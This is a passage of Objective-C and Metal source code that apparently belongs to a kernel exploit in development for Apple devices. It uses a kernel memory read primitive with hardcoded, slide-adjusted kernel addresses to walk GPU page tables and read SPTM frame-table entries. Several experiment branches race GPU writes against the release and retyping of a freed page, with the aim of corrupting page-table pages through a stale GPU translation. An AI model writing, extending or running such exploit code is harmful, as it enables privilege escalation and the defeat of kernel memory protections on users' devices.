                        [en endEncoding];
                    }
                    [cb commit]; [cb waitUntilCompleted];
                }
                uint64_t w[128]; memset(w, 0, sizeof w);
                for (int c = 4; c < 16; ++c) RawRead(TTBAT + (uint64_t)c * 16, &w[c*2], 16);
                int slot = -1, rule = 0;
                // 1) newly valid slot
                for (int c = 63; c >= 4; --c) if ((w[c*2] & 1) && !(before[c*2] & 1)) { slot = c; rule = 1; break; }
                // 2) same slot reused but d0 changed
                if (slot < 0)
                    for (int c = 63; c >= 4; --c) if ((w[c*2] & 1) && w[c*2] != before[c*2]) { slot = c; rule = 2; break; }
                // 3) fallback: highest valid in 4..63
                if (slot < 0)
                    for (int c = 63; c >= 4; --c) if (w[c*2] & 1) { slot = c; rule = 3; break; }
                if (slot < 0) { PLog(@"ATT%d no valid ctx slot", attempt); dev=nil; q=nil; continue; }
                uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
                PLog(@"ATT%d slot=%d rule=%d root=%#llx d0=%016llx before=%016llx",
                     attempt, slot, rule, gpuRootPA, w[slot*2], before[slot*2]);
                if (attempt == 0) {
                    for (int c = 4; c < 16; ++c)
                        PLog(@"ATT0 ctx[%d] before=%016llx now=%016llx", c, before[c*2], w[c*2]);
                }
                if (gpuRootPA >= guard) { PLog(@"ATT%d root=%#llx above guard slot=%d rule=%d beforeD0=%016llx nowD0=%016llx", attempt, gpuRootPA, slot, rule, before[slot*2], w[slot*2]); dev=nil; q=nil; if (++rootAbove >= 3) break; continue; }
                rootAbove = 0;
                // single-entry reads (8B each) instead of full 16KB table reads:
                // 16KB over the krw bulk transport takes ~1.4s, an 8B read ~13ms.
                int okAll = 1;
                for (int i = 0; i < 4 && okAll; ++i) {
                    uint64_t gva = (uint64_t)vics[i].gpuAddress;
                    uint64_t l0=(gva>>36)&0x7ff, l1=(gva>>25)&0x7ff, l2=(gva>>14)&0x7ff;
                    uint64_t e0 = 0;
                    if (!RawRead(gpuRootPA + delta + l0*8ULL, &e0, 8)) { okAll=0; break; }
                    uint64_t p1 = e0 & tm;
                    if ((e0&3)!=3 || p1 >= guard) { PLog(@"ATT%d V%d e0=%016llx p1=%#llx", attempt, i, e0, p1); okAll=0; break; }
                    uint64_t e1 = 0;
                    if (!RawRead(p1 + delta + l1*8ULL, &e1, 8)) { okAll=0; break; }
                    uint64_t p2 = e1 & tm;
                    if ((e1&3)!=3 || p2 >= guard) { PLog(@"ATT%d V%d e1=%016llx p2=%#llx", attempt, i, e1, p2); okAll=0; break; }
                    uint64_t e2 = 0;
                    if (!RawRead(p2 + delta + l2*8ULL, &e2, 8)) { okAll=0; break; }
                    uint64_t leaf = e2 & tm;
                    if ((e2&3)!=3 || leaf >= guard || leaf < vmLo || leaf >= vmHi) { PLog(@"ATT%d V%d e2=%016llx leaf=%#llx", attempt, i, e2, leaf); okAll=0; break; }
                    vpa[i] = leaf;
                    vE2[i] = e2;
                    vE0[i] = e0;
                    vP2[i] = p2;
                    vL2[i] = (uint32_t)l2;
                }
                if (!okAll) { memset(vpa, 0, sizeof vpa); dev=nil; q=nil; continue; }
                anchored = 1;
                anchoredRoot = gpuRootPA;
                anchoredSlot = slot;
                PLog(@"ATT%d ANCHORED slot=%d root=%#llx beforeD0=%016llx nowD0=%016llx", attempt, slot, gpuRootPA, before[slot*2], w[slot*2]);
                for (int i = 0; i < 4; ++i)
                    PLog(@"  V%d gva=%#llx pa=%#llx", i, (uint64_t)vics[i].gpuAddress, vpa[i]);
            }
            if (!anchored) { PLog(@"no anchored victim"); exit(7); }
            PLog(@"detachBacking responds=%d", (int)[vics[0] respondsToSelector:dbs]);

            // PHASE4_RECON: dump the full vm_page (8 qwords) for the victims
            // before/after GPU unpin, then scan the per-CPU allocator region
            // (0xfffffe000b78c2c0 = x22 base in vm_page_alloc) for free-list
            // heads (qwords pointing into the vm_pages array).
            #define PGADDR(pa) (pagesPtr + (((pa) >> 14) - (uint64_t)firstPnum) * 0x40ULL)
            #define DUMPPG(tag, i) do { \
                uint64_t q[8]; memset(q, 0, sizeof q); \
                uint64_t vpg = PGADDR(vpa[i]); \
                BOOL ok = RawRead(vpg, q, 64); \
                PLog(@"PG %-8s V%d t=%llu pg=%#llx ok=%d q0=%016llx q1=%016llx q2=%016llx q3=%016llx q4=%016llx q5=%016llx q6=%016llx q7=%016llx", \
                     tag, i, (unsigned long long)(mach_absolute_time()/1000000ULL), vpg, ok, \
                     q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7]); \
            } while (0)

            PLog(@"=== PHASE4_RECON t0 ===");
            for (int i = 0; i < 4; ++i) { META32("t0", vpa[i]); DUMPPG("t0", i); }

            int unpinned = 0;
            for (int t = 0; t < 600 && !unpinned; ++t) {
                META32("w", vpa[0]);
                if (g_lastQ != 14) unpinned = 1;
                else usleep(5000);
            }
            PLog(@"### unpinned=%d at t=%llu", unpinned, (unsigned long long)(mach_absolute_time()/1000000ULL));
            for (int i = 0; i < 4; ++i) DUMPPG("unpin", i);
            {
                PLog(@"F80 V0 gva=%#llx l0=%llu root=%#llx",
                     (uint64_t)vics[0].gpuAddress,
                     ((uint64_t)vics[0].gpuAddress >> 36) & 0x7ff,
                     anchoredRoot);
                for (int i = 0; i < 64; ++i) {
                    uint64_t v = 0;
                    RawRead(anchoredRoot + delta + (uint64_t)i * 8, &v, 8);
                    if (v) PLog(@"F80 root[%d]=%016llx", i, v);
                }
                uint64_t TTBAT2 = 0, slotD0 = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT2, 8);
                RawRead(TTBAT2 + (uint64_t)anchoredSlot * 16, &slotD0, 8);
                uint64_t newRoot = slotD0 & 0x3FFFFFFC000ULL;
                PLog(@"F80 now slot=%d d0=%016llx newRoot=%#llx (old=%#llx)",
                     anchoredSlot, slotD0, newRoot, anchoredRoot);
                uint64_t gva = (uint64_t)vics[0].gpuAddress;
                uint64_t nl0=(gva>>36)&0x7ff, nl1=(gva>>25)&0x7ff, nl2=(gva>>14)&0x7ff;
                uint64_t ne0=0, ne1=0, ne2=0;
                RawRead(newRoot + delta + nl0*8, &ne0, 8);
                uint64_t np1 = ne0 & tm;
                if ((ne0&3)==3 && np1 < guard) RawRead(np1 + delta + nl1*8, &ne1, 8);
                uint64_t np2 = ne1 & tm;
                if ((ne1&3)==3 && np2 < guard) RawRead(np2 + delta + nl2*8, &ne2, 8);
                PLog(@"F80 newwalk l0=%llu ne0=%016llx ne1=%016llx ne2=%016llx leaf=%#llx vpa0=%#llx",
                     nl0, ne0, ne1, ne2, ne2 & tm, vpa[0]);
            }

            // PHASE4_FORGE29: fast unpin -> wait FTE rd==0 && wx==0 ->
            // release -> write-fault workers -> catch allocation; no head
            // push (qs=3 push corrupts the laundry queue). FTE oracle checks
            // whether SPTM retypes to XNU_PAGE_TABLE (0x14) at wx=0.
            uint64_t fpn = vpa[0] >> 14;
            uint64_t fteAddr = 0xfffffdf000000000ULL + (fpn - 0x4001293ULL) * 16ULL;
            #define FTE29(tag) do { \
                uint64_t fw[2]; memset(fw, 0, sizeof fw); \
                BOOL fok = RawRead(fteAddr, fw, 16); \
                PLog(@"F29 %-5s t=%llu qs=%d wire=%d ok=%d type=%u rd=%u wx=%u w0=%016llx w1=%016llx", \
                     tag, (unsigned long long)(mach_absolute_time()/1000000ULL), \
                     g_lastQ, g_lastW, fok, \
                     (unsigned)((fw[0] >> 16) & 0xff), \
                     (unsigned)(fw[1] & 0xffffffff), \
                     (unsigned)((fw[1] >> 32) & 0xffffffff), fw[0], fw[1]); \
            } while (0)
            {
                uint64_t g0 = 0, g1 = 0;
                BOOL ok0 = RawRead(0xfffffe0007eb8e70ULL + slide, &g0, 8);
                BOOL ok1 = RawRead(0xfffffe0007eb8e78ULL + slide, &g1, 8);
                PLog(@"F90 slide=%#llx global=%016llx/%016llx ok=%d/%d pmap=%#llx rootPA=%#llx rootVA=%#llx",
                     slide, g0, g1, ok0, ok1, pmap, rootPA, rootVA);
                // ---- F91: MTE tag verification for pmap reads.
                // run92 panic: "Kernel tag check fault (expected tagged
                // address: 0xf2fffe1e3a8e6530)", far=0xfffffe1e3a8e6530 — the
                // stored pmap pointer carries an MTE tag (bits 59:56 = 2) and
                // the old F91 stripped it, so the kernel load tag-mismatched.
                // Keep the tagged pointer and read pmap fields with it. ----
                if (getenv("F91") != NULL) {
                    uint64_t tag = (pmap >> 56) & 0xf;
                    uint64_t pmapNoTag = (pmap & ~0x0F00000000000000ULL) | 0x0F00000000000000ULL;
                    uint64_t stripped = Strip(pmap);
                    PLog(@"F91 begin pmap=%#llx tag=%#llx untagged=%#llx xpacd=%#llx",
                         pmap, tag, pmapNoTag, stripped);
                    uint64_t r0 = 0, r8 = 0;
                    BOOL okr0 = RawRead(pmap, &r0, 8);
                    BOOL okr8 = RawRead(pmap + 8, &r8, 8);
                    PLog(@"F91 tagged root ok=%d/%d rootVA=%#llx rootPA=%#llx (want %#llx/%#llx)",
                         okr0, okr8, r0, r8, rootVA, rootPA);
                    uint64_t v1b0 = 0, v1b8 = 0, v100 = 0, v120 = 0;
                    BOOL ok1b0 = RawRead(pmap + 0x1b0, &v1b0, 8);
                    BOOL ok1b8 = RawRead(pmap + 0x1b8, &v1b8, 8);
                    BOOL ok100 = RawRead(pmap + 0x100, &v100, 8);
                    BOOL ok120 = RawRead(pmap + 0x120, &v120, 8);
                    PLog(@"F91 pmap+1b0 ok=%d val=%016llx", ok1b0, v1b0);
                    PLog(@"F91 pmap+1b8 ok=%d val=%016llx", ok1b8, v1b8);
                    PLog(@"F91 pmap+100 ok=%d val=%016llx", ok100, v100);
                    PLog(@"F91 pmap+120 ok=%d val=%016llx", ok120, v120);
                    PLog(@"F91 done");
                    UATWriteReport(@"stage3_unpin32.log");
                    exit(0);
                }
            }
            META32("pre", vpa[0]);
            FTE29("pre");
            {
                uint64_t rpn = rootPA >> 14;
                uint64_t rfte = 0xfffffdf000000000ULL + (rpn - 0x4001293ULL) * 16ULL;
                uint64_t rw[2]; memset(rw, 0, sizeof rw);
                BOOL rok = RawRead(rfte, rw, 16);
                PLog(@"F29 CAL rootPA=%#llx rfte=%#llx ok=%d w0=%016llx w1=%016llx type=%u rd=%u wx=%u",
                     rootPA, rfte, rok, rw[0], rw[1],
                     (unsigned)((rw[0] >> 16) & 0xff),
                     (unsigned)(rw[1] & 0xffffffff),
                     (unsigned)((rw[1] >> 32) & 0xffffffff));
            }
            int zeroRef = 0;
            for (int w = 0; w < 60; ++w) {
                uint64_t fw[2]; memset(fw, 0, sizeof fw);
                RawRead(fteAddr, fw, 16);
                uint32_t rd = (uint32_t)(fw[1] & 0xffffffff);
                uint32_t wx = (uint32_t)(fw[1] >> 32);
                if (rd == 0 && wx == 0) { zeroRef = 1; break; }
                usleep(2000);
            }
            PLog(@"F29 zeroRef=%d t=%llu", zeroRef,
                 (unsigned long long)(mach_absolute_time()/1000000ULL));
            memset((void *)g_f15cnt, 0, sizeof g_f15cnt);
            g_f15run = 1;
            pthread_t fth[6];
            for (int t = 0; t < 6; ++t)
                pthread_create(&fth[t], NULL, F15FaultThread, (void *)(intptr_t)t);
            usleep(1000);
            if (vics[0] && vics[0].contents) memset(vics[0].contents, 0, g_victim_sz);
            // ---- v108 (GPU writer): queue many compute writes to the victim
            // GPU VA BEFORE release so some GPU stores are still in flight when
            // the backing page is freed and retyped to type=20 (L3 table).
            // If a stale GMMU translation survives the retype TLBI (trust-based
            // on 24A437), a GPU store can land in the page-table page.
            if (getenv("F86V108") != NULL) {
                NSString *srcW = @"#include <metal_stdlib>\nusing namespace metal;\n"
                  "kernel void gw(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g & 2047] = 0xDEADBEEFCAFEBABEULL; }\n";
                NSError *errW = nil;
                id<MTLLibrary> libW = [dev newLibraryWithSource:srcW options:nil error:&errW];
                id<MTLComputePipelineState> psoW = libW ? [dev newComputePipelineStateWithFunction:[libW newFunctionWithName:@"gw"] error:&errW] : nil;
                PLog(@"F86 v108 psoW=%p err=%s", psoW, errW ? errW.localizedDescription.UTF8String : "-");
                if (psoW && vics[0]) {
                    int nq = 32;
                    const char *qenv = getenv("F86V108Q"); if (qenv) nq = atoi(qenv);
                    for (int k = 0; k < nq; ++k) {
                        id<MTLCommandBuffer> cbw = [q commandBuffer];
                        id<MTLComputeCommandEncoder> enw = [cbw computeCommandEncoder];
                        [enw setComputePipelineState:psoW];
                        [enw setBuffer:vics[0] offset:0 atIndex:0];
                        [enw dispatchThreads:MTLSizeMake(4096,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                        [enw endEncoding];
                        [cbw commit];
                    }
                    PLog(@"F86 v108 queued=%d gpu writes (no wait)", nq);
                }
            }
            // ---- v109 (GPU writer via MTL4 raw setAddress): like v108 but the
            // GPU stores come from a MTL4 compute stream that addresses the
            // victim's GPU VA as a RAW address (no MTLBuffer reference kept),
            // so the victim buffer can actually be released/retyped while the
            // GPU stores are in flight.  Marker value 0xDEADBEEFCAFEBABE.
            if (getenv("F86V109") != NULL && vics[0]) {
                uint64_t gv = (uint64_t)vics[0].gpuAddress;
                NSError *e4 = nil;
                MTL4CommandQueueDescriptor *qd = [[MTL4CommandQueueDescriptor alloc] init];
                id<MTL4CommandQueue> m4q = [dev newMTL4CommandQueueWithDescriptor:qd error:&e4];
                MTL4CommandAllocatorDescriptor *ald = [[MTL4CommandAllocatorDescriptor alloc] init];
                id<MTL4CommandAllocator> alloc = [dev newCommandAllocatorWithDescriptor:ald error:&e4];
                MTL4ArgumentTableDescriptor *ad = [[MTL4ArgumentTableDescriptor alloc] init];
                ad.maxBufferBindCount = 4;
                id<MTL4ArgumentTable> at = [dev newArgumentTableWithDescriptor:ad error:&e4];
                NSString *srcW = @"#include <metal_stdlib>\nusing namespace metal;\n"
                  "kernel void gw(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g & 2047] = 0xDEADBEEFCAFEBABEULL; }\n";
                id<MTLLibrary> libW = [dev newLibraryWithSource:srcW options:nil error:&e4];
                id<MTLComputePipelineState> psoW = libW ? [dev newComputePipelineStateWithFunction:[libW newFunctionWithName:@"gw"] error:&e4] : nil;
                PLog(@"F86 v109 m4q=%p alloc=%p at=%p psoW=%p gva=%#llx err=%s", m4q, alloc, at, psoW, gv, e4 ? e4.localizedDescription.UTF8String : "-");
                if (m4q && alloc && at && psoW) {
                    [at setAddress:(MTLGPUAddress)gv atIndex:0];
                    int nq = 32;
                    const char *qenv = getenv("F86V109Q"); if (qenv) nq = atoi(qenv);
                    for (int k = 0; k < nq; ++k) {
                        id<MTL4CommandBuffer> cb4 = [dev newCommandBuffer];
                        [cb4 beginCommandBufferWithAllocator:alloc];
                        {
                            id<MTL4ComputeCommandEncoder> en4 = [cb4 computeCommandEncoder];
                            [en4 setComputePipelineState:psoW];
                            [en4 setArgumentTable:at];
                            [en4 dispatchThreads:MTLSizeMake(4096,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                            [en4 endEncoding];
                        }
                        [cb4 endCommandBuffer];
                        [m4q commit:&cb4 count:1 options:nil];
                    }
                    PLog(@"F86 v109 queued=%d MTL4 raw-addr GPU writes (no wait)", nq);
                }
            }
            // ---- v110: continuous MTL4 raw-addr GPU writer thread (runs across
            // purge/release/retype) so some GPU store may land AFTER the kernel
            // has zeroed/reused the page as an L3 table (type=20).
            static pthread_t v110th;
            if (getenv("F86V110") != NULL && vics[0]) {
                uint64_t gv = (uint64_t)vics[0].gpuAddress;
                NSError *e4 = nil;
                MTL4CommandQueueDescriptor *qd = [[MTL4CommandQueueDescriptor alloc] init];
                g_v110q = [dev newMTL4CommandQueueWithDescriptor:qd error:&e4];
                MTL4CommandAllocatorDescriptor *ald = [[MTL4CommandAllocatorDescriptor alloc] init];
                g_v110alloc = [dev newCommandAllocatorWithDescriptor:ald error:&e4];
                MTL4ArgumentTableDescriptor *ad = [[MTL4ArgumentTableDescriptor alloc] init];
                ad.maxBufferBindCount = 4;
                g_v110at = [dev newArgumentTableWithDescriptor:ad error:&e4];
                NSString *srcW = @"#include <metal_stdlib>\nusing namespace metal;\n"
                  "kernel void gw(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g & 2047] = 0xDEADBEEFCAFEBABEULL; }\n";
                id<MTLLibrary> libW = [dev newLibraryWithSource:srcW options:nil error:&e4];
                g_v110pso = libW ? [dev newComputePipelineStateWithFunction:[libW newFunctionWithName:@"gw"] error:&e4] : nil;
                g_v110dev = dev;
                PLog(@"F86 v110 q=%p alloc=%p at=%p pso=%p gva=%#llx err=%s", g_v110q, g_v110alloc, g_v110at, g_v110pso, gv, e4 ? e4.localizedDescription.UTF8String : "-");
                if (g_v110q && g_v110alloc && g_v110at && g_v110pso) {
                    [g_v110at setAddress:(MTLGPUAddress)gv atIndex:0];
                    if (getenv("F86V112") != NULL && vics[0]) {
                        // controlE: wr kernel (o[g], 2048 threads) to victim BEFORE release
                        NSString *srcE = @"#include <metal_stdlib>\nusing namespace metal;\n"
                          "kernel void wr(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g]=0xDEADBEEFCAFEBABEULL; }\n";
                        NSError *eE = nil;
                        id<MTLLibrary> lE = [dev newLibraryWithSource:srcE options:nil error:&eE];
                        id<MTLComputePipelineState> pE = lE ? [dev newComputePipelineStateWithFunction:[lE newFunctionWithName:@"wr"] error:&eE] : nil;
                        PLog(@"F86 v112 controlE pE=%p err=%s", pE, eE ? eE.localizedDescription.UTF8String : "-");
                        if (pE) {
                            memset((void *)vics[0].contents, 0, g_victim_sz);
                            id<MTL4CommandBuffer> cbd = [dev newCommandBuffer];
                            [cbd beginCommandBufferWithAllocator:g_v110alloc];
                            id<MTL4ComputeCommandEncoder> end = [cbd computeCommandEncoder];
                            [end setComputePipelineState:pE];
                            [end setArgumentTable:g_v110at];
                            [end dispatchThreads:MTLSizeMake(g_victim_sz/8,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                            [end endEncoding];
                            [cbd endCommandBuffer];
                            [g_v110q commit:&cbd count:1 options:nil];
                            usleep(50000);
                            int dch = 0;
                            for (NSUInteger i = 0; i < g_victim_sz/8; ++i) if (((uint64_t *)vics[0].contents)[i] == 0xDEADBEEFCAFEBABEULL) dch++;
                            PLog(@"F86 v112 controlE wr-victim before release marker=%d/2048", dch);
                            // controlF: fresh 16KB buffer via MTL4 raw write (size test)
                            for (int szk = 1; szk <= 4; ++szk) {
                                NSUInteger bsz = (NSUInteger)szk * 4096;
                                id<MTLBuffer> b16 = [dev newBufferWithLength:bsz options:MTLResourceStorageModeShared];
                                if (!b16) continue;
                                memset(b16.contents, 0, bsz);
                                [g_v110at setAddress:(MTLGPUAddress)(uint64_t)b16.gpuAddress atIndex:0];
                                id<MTL4CommandBuffer> cbf = [dev newCommandBuffer];
                                [cbf beginCommandBufferWithAllocator:g_v110alloc];
                                id<MTL4ComputeCommandEncoder> enf = [cbf computeCommandEncoder];
                                [enf setComputePipelineState:pE];
                                [enf setArgumentTable:g_v110at];
                                [enf dispatchThreads:MTLSizeMake((NSUInteger)(bsz/8),1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                                [enf endEncoding];
                                [cbf endCommandBuffer];
                                [g_v110q commit:&cbf count:1 options:nil];
                                usleep(50000);
                                int fch = 0;
                                for (NSUInteger i = 0; i < bsz/8; ++i) if (((uint64_t *)b16.contents)[i] == 0xDEADBEEFCAFEBABEULL) fch++;
                                PLog(@"F86 v112 controlF size=%lu gva=%#llx marker=%d/%lu", (unsigned long)bsz, (uint64_t)b16.gpuAddress, fch, (unsigned long)(bsz/8));
                                [g_v110at setAddress:(MTLGPUAddress)gv atIndex:0];
                            }
                        }
                    }
                    g_v110run = 1; g_v110cnt = 0;
                    pthread_create(&v110th, NULL, V110WriterThread, NULL);
                    PLog(@"F86 v110 writer thread started");
                }
            }
            // ---- v113: argbuf pointer-slot writer setup (target = victim GPU VA)
            if (getenv("F86V113") != NULL && vics[0]) {
                g_v113gva = (uint64_t)vics[0].gpuAddress;
                NSError *e13 = nil;
                NSString *src13 = @"#include <metal_stdlib>\nusing namespace metal;\n"
                  "struct Args { device ulong* p; };\n"
                  "kernel void wr(device Args& a [[buffer(0)]], uint gid [[thread_position_in_grid]]) {\n"
                  "  a.p[gid] = 0xDEADBEEFCAFEBABEULL;\n"
                  "}\n";
                id<MTLLibrary> l13 = [dev newLibraryWithSource:src13 options:nil error:&e13];
                g_v113pso = l13 ? [dev newComputePipelineStateWithFunction:[l13 newFunctionWithName:@"wr"] error:&e13] : nil;
                MTLArgumentDescriptor *d13 = [MTLArgumentDescriptor argumentDescriptor];
                d13.index = 0; d13.dataType = MTLDataTypePointer; d13.access = MTLArgumentAccessReadWrite;
                id<MTLArgumentEncoder> ae13 = [dev newArgumentEncoderWithArguments:@[d13]];
                NSUInteger len13 = ae13 ? ae13.encodedLength : 0;
                g_v113arg = ae13 ? [dev newBufferWithLength:MAX(len13,(NSUInteger)64) options:MTLResourceStorageModeShared] : nil;
                if (g_v113arg) {
                    memset(g_v113arg.contents, 0x55, g_v113arg.length);
                    [ae13 setArgumentBuffer:g_v113arg offset:0];
                    [ae13 setBuffer:vics[0] offset:0 atIndex:0];
                    uint8_t *ap13 = (uint8_t *)g_v113arg.contents;
                    int off13 = -1;
                    for (NSUInteger q = 0; q*8 < g_v113arg.length; ++q) {
                        uint64_t v = *(uint64_t *)(ap13 + q*8);
                        if (v != 0x5555555555555555ULL) { off13 = (int)(q*8); break; }
                    }
                    g_v113off = off13;
                    PLog(@"F86 v113 argbuf len=%lu ptrOff=%d pso=%p gva=%#llx err=%s", (unsigned long)len13, off13, g_v113pso, g_v113gva, e13 ? e13.localizedDescription.UTF8String : "-");
                    if (off13 >= 0 && g_v113pso) {
                        // rewrite slot to the victim's raw GPU VA
                        *(uint64_t *)(ap13 + off13) = g_v113gva;
                        g_v113q = q;
                        // positive control: one synchronous write through the slot
                        memset(vics[0].contents, 0, g_victim_sz);
                        id<MTLCommandBuffer> cb13 = [q commandBuffer];
                        id<MTLComputeCommandEncoder> en13 = [cb13 computeCommandEncoder];
                        [en13 setComputePipelineState:g_v113pso];
                        [en13 setBuffer:g_v113arg offset:0 atIndex:0];
                        [en13 useResource:g_v113arg usage:MTLResourceUsageRead];
                        if (getenv("F86V121") == NULL)
                            [en13 useResource:vics[0] usage:MTLResourceUsageWrite];
                        [en13 dispatchThreads:MTLSizeMake(2048,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                        [en13 endEncoding];
                        [cb13 commit]; [cb13 waitUntilCompleted];
                        if (getenv("F86V121") != NULL) {
                            // classic encoder write to vics[0] to try to set SAPT write perm without residency
                            NSString *src121 = @"#include <metal_stdlib>\nusing namespace metal;\n"
                              "kernel void wr121(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g]=0xDEADBEEFCAFEBABEULL; }\n";
                            NSError *e121 = nil;
                            id<MTLLibrary> l121 = [dev newLibraryWithSource:src121 options:nil error:&e121];
                            id<MTLComputePipelineState> p121 = l121 ? [dev newComputePipelineStateWithFunction:[l121 newFunctionWithName:@"wr121"] error:&e121] : nil;
                            PLog(@"F86 v121 p121=%p err=%s", p121, e121 ? e121.localizedDescription.UTF8String : "-");
                            if (p121) {
                                memset(vics[0].contents, 0, g_victim_sz);
                                @autoreleasepool {
                                    id<MTLCommandBuffer> cb121 = [q commandBuffer];
                                    id<MTLComputeCommandEncoder> en121 = [cb121 computeCommandEncoder];
                                    [en121 setComputePipelineState:p121];
                                    [en121 setBuffer:vics[0] offset:0 atIndex:0];
                                    [en121 dispatchThreads:MTLSizeMake(2048,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                                    [en121 endEncoding];
                                    [cb121 commit]; [cb121 waitUntilCompleted];
                                }
                                int c121 = 0;
                                for (int i = 0; i < 2048; ++i) if (((uint64_t *)vics[0].contents)[i] == 0xDEADBEEFCAFEBABEULL) c121++;
                                PLog(@"F86 v121 classic write marker=%d/2048", c121);
                            }
                        }
                        PLog(@"F86 v113 control cb13 status=%ld slot=%#llx", (long)cb13.status, *(uint64_t *)((uint8_t *)g_v113arg.contents + off13));
                        if (getenv("F86V116") != NULL) {
                            // release command buffer/encoder to drop residency, then check wire
                            @autoreleasepool { en13 = nil; cb13 = nil; }
                            PLog(@"F86 v116 cb released");
                        }
                        int c13 = 0;
                        for (int i = 0; i < 2048; ++i) if (((uint64_t *)vics[0].contents)[i] == 0xDEADBEEFCAFEBABEULL) c13++;
                        PLog(@"F86 v113 control argbuf write marker=%d/2048", c13);
                        if (getenv("F86V118") == NULL) {
                            g_v113run = 1; g_v113cnt = 0;
                            pthread_create(&g_v113th, NULL, V113WriterThread, NULL);
                            PLog(@"F86 v113 writer thread started");
                        } else {
                            PLog(@"F86 v118 defer writer start until after purge");
                        }
                        if (getenv("F86V115") != NULL) {
                            // stop writer thread before purge to see if unpin works
                            g_v113run = 0;
                            pthread_join(g_v113th, NULL);
                            PLog(@"F86 v115 writer stopped pre-purge cnt=%ld", g_v113cnt);
                        }
                        if (getenv("F86V120") != NULL) {
                            int wms = 300;
                            const char *wenv = getenv("F86V120_WAIT_MS");
                            if (wenv) wms = atoi(wenv);
                            usleep((useconds_t)(wms * 1000));
                            PLog(@"F86 v120 waited %d ms after control", wms);
                        }
                        if (getenv("F86V114") != NULL) {
                            memset(vics[0].contents, 0, g_victim_sz);
                            usleep(100000);
                            int c14 = 0;
                            for (int i = 0; i < 2048; ++i) if (((uint64_t *)vics[0].contents)[i] == 0xDEADBEEFCAFEBABEULL) c14++;
                            PLog(@"F86 v114 writer-without-useResource marker=%d/2048", c14);
                        }
                    }
                }
            }
            if (vics[0]) { g_v111gva = (uint64_t)vics[0].gpuAddress; g_v111cpu = vics[0].contents; }
            NSUInteger ps = 0;
            if ([vics[0] respondsToSelector:@selector(setPurgeableState:)])
                ps = [vics[0] setPurgeableState:MTLPurgeableStateEmpty];
            PLog(@"F29 purge=%lu t=%llu", (unsigned long)ps,
                 (unsigned long long)(mach_absolute_time()/1000000ULL));
            vics[0] = nil;
            if (getenv("F86V118") != NULL && getenv("F86V113") != NULL) {
                int dly = 0;
                const char *denv = getenv("F86V119_DELAY_US");
                if (denv) dly = atoi(denv);
                if (dly > 0) usleep((useconds_t)dly);
                g_v113run = 1; g_v113cnt = 0;
                pthread_create(&g_v113th, NULL, V113WriterThread, NULL);
                PLog(@"F86 v118/v119 argbuf writer started post-release delay_us=%d", dly);
            }
            // ---- v111: start the MTL4 raw-addr GPU writer AFTER release, so
            // writes ride the async teardown window (stale GMMU translation)
            // while the kernel reallocates/retypes the page.
            if (getenv("F86V111") != NULL) {
                static pthread_t v111th;
                uint64_t gv111 = g_v111gva;
                NSError *e4 = nil;
                MTL4CommandQueueDescriptor *qd = [[MTL4CommandQueueDescriptor alloc] init];
                g_v110q = [dev newMTL4CommandQueueWithDescriptor:qd error:&e4];
                MTL4CommandAllocatorDescriptor *ald = [[MTL4CommandAllocatorDescriptor alloc] init];
                g_v110alloc = [dev newCommandAllocatorWithDescriptor:ald error:&e4];
                MTL4ArgumentTableDescriptor *ad = [[MTL4ArgumentTableDescriptor alloc] init];
                ad.maxBufferBindCount = 4;
                g_v110at = [dev newArgumentTableWithDescriptor:ad error:&e4];
                NSString *srcW = @"#include <metal_stdlib>\nusing namespace metal;\n"
                  "kernel void gw(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ o[g & 2047] = 0xDEADBEEFCAFEBABEULL; }\n";
                id<MTLLibrary> libW = [dev newLibraryWithSource:srcW options:nil error:&e4];
                g_v110pso = libW ? [dev newComputePipelineStateWithFunction:[libW newFunctionWithName:@"gw"] error:&e4] : nil;
                g_v110dev = dev;
                PLog(@"F86 v111 q=%p at=%p pso=%p gva=%#llx err=%s", g_v110q, g_v110at, g_v110pso, gv111, e4 ? e4.localizedDescription.UTF8String : "-");
                if (g_v110q && g_v110alloc && g_v110at && g_v110pso) {
                    [g_v110at setAddress:(MTLGPUAddress)gv111 atIndex:0];
                    if (getenv("F86V112") != NULL) {
                        // exact replication of mtl4_detach FIRE2 (proven working
                        // on T8150): kernel rd copies p[g] -> o[g] via raw setAddress
                        static id<MTLBuffer> v112in = nil, v112out = nil;
                        if (!v112in) {
                            v112in = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
                            v112out = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
                            for (int i = 0; i < 64; ++i) ((uint32_t *)v112in.contents)[i] = 0xAAAA0000u | (uint32_t)i;
                            memset(v112out.contents, 0, 256);
                        }
                        PLog(@"F86 v112 in=%p gva=%#llx out=%p gva=%#llx",
                             v112in, v112in ? (uint64_t)v112in.gpuAddress : 0, v112out, v112out ? (uint64_t)v112out.gpuAddress : 0);
                        if (v112in && v112out) {
                            NSString *src2 = @"#include <metal_stdlib>\nusing namespace metal;\n"
                              "kernel void rd(device const uint* p[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=p[g];}\n";
                            NSError *e5 = nil;
                            id<MTLLibrary> l2 = [dev newLibraryWithSource:src2 options:nil error:&e5];
                            id<MTLComputePipelineState> p2 = l2 ? [dev newComputePipelineStateWithFunction:[l2 newFunctionWithName:@"rd"] error:&e5] : nil;
                            PLog(@"F86 v112 p2=%p err=%s", p2, e5 ? e5.localizedDescription.UTF8String : "-");
                            if (p2) {
                                [g_v110at setAddress:(MTLGPUAddress)(uint64_t)v112in.gpuAddress atIndex:0];
                                [g_v110at setAddress:(MTLGPUAddress)(uint64_t)v112out.gpuAddress atIndex:1];
                                memset(v112out.contents, 0, 256);
                                id<MTL4CommandBuffer> cb4 = [dev newCommandBuffer];
